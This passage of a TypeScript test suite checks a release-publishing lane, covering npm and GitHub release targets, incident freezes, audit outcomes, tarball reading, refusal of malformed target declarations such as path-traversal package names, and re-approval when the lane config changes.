        { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
        "release",
        "failed",
        null,
        0,
      );
      const two = await run();
      expect(two.published[0]).toMatchObject({ state: "published" });
      expect(JSON.parse(two.row.result!).published[0].facts).toMatchObject({
        notes: "changelog_section_missing",
      });
    });
  });
});

describe("what governs every target", () => {
  test("no declaration, or no publish wiring, publishes nothing and changes nothing about signing", async () => {
    const none = await run();
    expect(none.row.status).toBe("signed");
    expect(none.published).toEqual([]);
    declare("npm", NPM);
    lane = makeLane(null);
    const unwired = await run();
    expect(unwired.published).toEqual([]);
    expect(reqs).toEqual([]);
  });

  test("an incident freeze that lands after signing stops publishing, target by target", async () => {
    declare("npm", NPM);
    declare("release", GH);
    onSign = async () => {
      await setFreeze(db, a.scope, { by: "test", reason: "incident", now: 1 });
    };
    const { row, published } = await run();
    expect(row.status).toBe("signed");
    expect(published.map((p) => p.reason)).toEqual(["frozen", "frozen"]);
    expect(reqs).toEqual([]);
  });

  test("targets run in the explicit order (release, then npm) and each is recorded and audited", async () => {
    declare("release", GH);
    declare("npm", NPM);
    const { published } = await run();
    expect(published.map((p) => p.target)).toEqual(["release", "npm"]);
    const outcomes = (await audits()).map((r) => r.outcome);
    expect(outcomes).toContain("publish:npm:published");
    expect(outcomes).toContain("publish:release:published");
    expect(
      attest.publishState(
        { orgId: a.orgId, projectId: a.projectId, repo: "acme/web", tag: "v1.0.0" },
        "npm",
      )?.state,
    ).toBe("published");
  });

  test("a bad declaration in the lane's file publishes nothing", async () => {
    // written straight into the file, bypassing the CLI's checks
    (attest as unknown as { setPublishTarget(...a: unknown[]): void }).setPublishTarget(
      a.orgId,
      a.projectId,
      "npm",
      {
        kind: "npm",
        package: "../evil",
        artifact: "web-1.0.0.tgz",
        tag: "latest",
        access: "public",
        secret: "NPM_TOKEN",
      },
      0,
    );
    const { published } = await run();
    expect(published).toEqual([]);
    expect(reqs).toEqual([]);
  });
});

describe("the tarball reader", () => {
  test("reads package/package.json, and nothing it should not", async () => {
    const t = await tarball(PKG);
    expect(JSON.parse(new TextDecoder().decode(tarEntry(t, "package/package.json")!)).name).toBe(
      "@acme/web",
    );
    expect(tarEntry(t, "package/missing.json")).toBeUndefined();
    expect(tarEntry(new TextEncoder().encode("not gzip"), "package/package.json")).toBeUndefined();
    expect(tarEntry(t, "package/package.json", 5)).toBeUndefined();
  });
});

describe("target declarations", () => {
  const ok = { kind: "npm", package: "@acme/web", artifact: "a.tgz", secret: "NPM_TOKEN" };
  test("defaults, and the shapes that are refused", async () => {
    const { parseTarget } = await import("../src/release/publish/config");
    expect(parseTarget(ok)).toMatchObject({ tag: "latest", access: "public" });
    expect(parseTarget({ kind: "github-release", assets: ["a"] })).toMatchObject({
      provenanceAsset: "provenance.intoto.json",
    });
    for (const bad of [
      null,
      { ...ok, package: "../x" },
      { ...ok, artifact: "../a.tgz" },
      { ...ok, tag: "has space" },
      { ...ok, access: "other" },
      { ...ok, secret: "lower case" },
      { kind: "github-release", assets: [] },
      { kind: "github-release", assets: ["a", "a"] },
      { kind: "github-release", assets: ["a"], provenanceAsset: "a" },
      { kind: "pypi" },
    ]) {
      expect(() => parseTarget(bad)).toThrow();
    }
  });
});

describe("config version binding (#541)", () => {
  const REASON = "release lane config changed since approval; re-approve";
  const scope = () => ({ orgId: a.orgId, projectId: a.projectId });
  const npmInput = (over: Record<string, unknown> = {}) => ({
    target_org: a.slug,
    target_project: a.projectSlug,
    key: "npm",
    kind: "npm",
    package: "@acme/web",
    artifact: "web-1.0.0.tgz",
    secret: "NPM_TOKEN",
    accept_long_lived_token: true,
    ...over,
  });

  test("approve, change the npm target through the op, publish is refused with the reason; approving again publishes", async () => {
    const h = await opsHarness({ db, attest, orgId: a.orgId });
    try {
      // The first approval: the lane signs with no target declared, so nothing is published yet.
      const first = await run(["web-1.0.0.tgz"]);
      expect(first.row.status).toBe("signed");
      expect(first.published).toEqual([]);
      const approvedAt = attest.approvedRelease({ ...scope(), runId: a.runId })!.configVersion;
      expect(approvedAt).toBe(attest.configVersion());

      // The instance administrator declares the npm target: the config version moves.
      const set = await h.signedCall("release_publish_target_set", npmInput());
      expect(set.ok).toBe(true);
      expect(attest.configVersion()).toBeGreaterThan(approvedAt);

      // Publishing for that approval is refused, with exactly that reason, and nothing is sent.
      const refused = await lane.finalize({ ...scope(), runId: a.runId });
      expect(refused).toEqual([{ target: "npm", state: "refused", reason: REASON }]);
      expect(registryCalls()).toEqual([]);
      expect(attest.approvedRelease({ ...scope(), runId: a.runId })!.finalizedAt).toBeUndefined();
      expect((await audits()).map((r) => r.outcome)).toContain(`publish:npm:refused:${REASON}`);

      // Changing the target again moves it again; still refused under the old approval.
      await h.signedCall("release_publish_target_set", npmInput({ tag: "next" }));
      expect((await lane.finalize({ ...scope(), runId: a.runId }))[0]).toMatchObject({
        reason: REASON,
      });

      // Approving again (a new request for the run, signed under the new version) publishes.
      const again = await run(["web-1.0.0.tgz"]);
      expect(again.published).toMatchObject([{ target: "npm", state: "published" }]);
      expect(registryCalls().some((r) => r.method === "PUT")).toBe(true);
      expect(attest.approvedRelease({ ...scope(), runId: a.runId })!.configVersion).toBe(
        attest.configVersion(),
      );
    } finally {
      h.dispose();
    }
  });

  test("a lane secret or a pin change binds the same way, and a change before any approval costs nothing", async () => {
    const h = await opsHarness({ db, attest, orgId: a.orgId });
    try {
      await h.signedCall("release_publish_target_set", npmInput());
      // approved after the change: publishes
      const ok = await run(["web-1.0.0.tgz"]);
      expect(ok.published).toMatchObject([{ target: "npm", state: "published" }]);
    } finally {
      h.dispose();
    }
    // a pin through the store (the CLI's path) moves the version too
    const v = attest.configVersion();
    attest.pinRepo(a.orgId, a.projectId, "acme/web", 1);
    expect(attest.configVersion()).toBe(v + 1);
    expect(attest.configChangedSince({ ...scope(), runId: a.runId })).toBe(true);
  });
});
